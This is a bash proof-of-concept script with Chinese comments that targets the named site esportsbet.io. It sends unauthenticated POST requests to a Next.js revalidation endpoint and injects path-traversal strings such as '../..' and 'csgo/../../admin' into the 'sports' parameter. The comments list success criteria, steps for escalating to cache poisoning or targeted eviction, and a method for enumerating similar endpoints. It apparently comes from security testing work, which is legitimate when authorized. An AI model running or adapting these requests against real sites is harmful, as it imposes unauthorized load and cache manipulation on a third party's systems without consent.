#!/usr/bin/env bash
# esportsbet.io（Next.js 13.5.11 pages router, trailingSlash=true）第 4 个未授权 ISR 重验证入口
# 入口：POST /api/bettingtips/prediction/  （仅 POST 可达，路径必须带结尾斜杠）
# 与 /api/revalidate* 三接口（见条目 esportsbet-nextjs-isr-revalidate-unauth）的关键区别：
#   - 那三个：重验证内部失败回 500 {"error":"Failed to revalidate ...: Invalid response 200"}，路径写死，
#     path/Host 操纵已被实测证否（见条目 esportsbet-isr-revalidate-ssrf-upgrade-refuted）
#   - 本入口：重验证【成功】回 200 {"message":"Revalidated /news/<sports>/prediction/Global"}，
#     且 sports 值未经白名单校验原样拼进重验证路径并回显（../、/ 穿越串均被接受）
#     → 本站首个"用户可控参数流入 res.revalidate 路径"的观测
# 危害边界：尚未用 x-nextjs-cache/Age 响应头变化坐实"任意目标页缓存被实际驱逐"，
#          只定未授权重验证 + 路径段注入嫌疑（medium）；升级缓存投毒/定向驱逐结论前必须先补这一步。
# ⚠ 每次成功调用 = 对 /news/<sports>/prediction/Global 整页 SSR 重渲染，有真实源站消耗，验证限速小流量，勿持续打。

T="${1:-https://esportsbet.io}"

echo "== [1] 基线：无凭据 POST，重验证成功回执（判据 A）"
curl -sk --noproxy '*' -X POST "$T/api/bettingtips/prediction/" \
  -H 'Content-Type: application/json' -d '{"sports":"csgo"}'; echo
# 预期: HTTP 200 {"message":"Revalidated /news/csgo/prediction/Global"}

echo "== [2] 路径段注入：sports 原样进入 revalidate 路径并回显（判据 B）"
curl -sk --noproxy '*' -X POST "$T/api/bettingtips/prediction/" \
  -H 'Content-Type: application/json' -d '{"sports":"../.."}'; echo
# 预期: HTTP 200 {"message":"Revalidated /news/../../prediction/Global"}

echo "== [3] 注入变体：穿越 + 跨段拼接均被接受并回显"
curl -sk --noproxy '*' -X POST "$T/api/bettingtips/prediction/" \
  -H 'Content-Type: application/json' -d '{"sports":"csgo/../../admin"}'; echo
# 预期: HTTP 200 {"message":"Revalidated /news/csgo/../../admin/prediction/Global"}
curl -sk --noproxy '*' -X POST "$T/api/bettingtips/prediction/" \
  -H 'Content-Type: application/json' -d '{"sports":"../../../api/revalidate/homepage"}'; echo
# 预期: HTTP 200 {"message":"Revalidated /news/../../../api/revalidate/homepage/prediction/Global"}

echo "== [4] 阴性对照：无效游戏 → 500，证明参数被真实消费而非静态回显（判据 C）"
curl -sk --noproxy '*' -X POST "$T/api/bettingtips/prediction/" \
  -H 'Content-Type: application/json' -d '{"sports":"xyz"}'; echo
# 预期: HTTP 500 {"message":"Error revalidating","error":{}}

echo "== [5] 参数门 / 方法门对照（判据 D）"
curl -sk --noproxy '*' -X POST "$T/api/bettingtips/prediction/" \
  -H 'Content-Type: application/json' -d '{}'; echo
# 预期: HTTP 400 {"message":"Sports parameter is required"}（只有参数校验分支，无 secret 分支）
curl -sk --noproxy '*' "$T/api/bettingtips/prediction/"; echo
# 预期: 405 Method Not Allowed（GET/OPTIONS 均拒，仅 POST 可达）

echo "== 判定成立判据（全部满足）"
echo "  A) 无凭据 POST 返回 200 且带 Revalidated 回执 = 成功进入 res.revalidate 并重验证成功"
echo "  B) sports 注入串（../、/）原样出现在 Revalidated 回显里 = 用户参数未做白名单直接拼路径"
echo "  C) 无效 sports → 500 = 参数被真实消费，排除纯静态回显假阳性"
echo "  D) 缺参 400 / GET 405 = 只有参数门与方法门，无鉴权层（全程无 401/403）"

echo "== 待坐实的升级方向（别越界宣称）"
echo "  - 对比重验证前后 x-nextjs-cache / Age 响应头变化，证明 /news/<sports>/prediction/Global 缓存确实被驱逐"
echo "  - 用注入串（如 ../../admin）后观察目标页缓存是否真被驱逐 → 坐实后才可升 cache-poisoning/定向缓存驱逐"

echo "== 失败常见原因"
echo "  - 路径没带结尾斜杠 → trailingSlash=true，/api/bettingtips/prediction 会被 308 重定向，补斜杠或加 -L"
echo "  - 返回 404 → 目标未部署该业务路由；可沿 /api/<业务段>/ 前缀枚举同类无鉴权重验证入口"
echo "  - 返回 401/403 → 该部署加了 secret 校验（如 x-Revalidate-Token 写法），本条不适用"
echo "  - sports 传无效值却回 200 → 该值未进渲染分支，换已验证可用的真实游戏名（csgo）再试"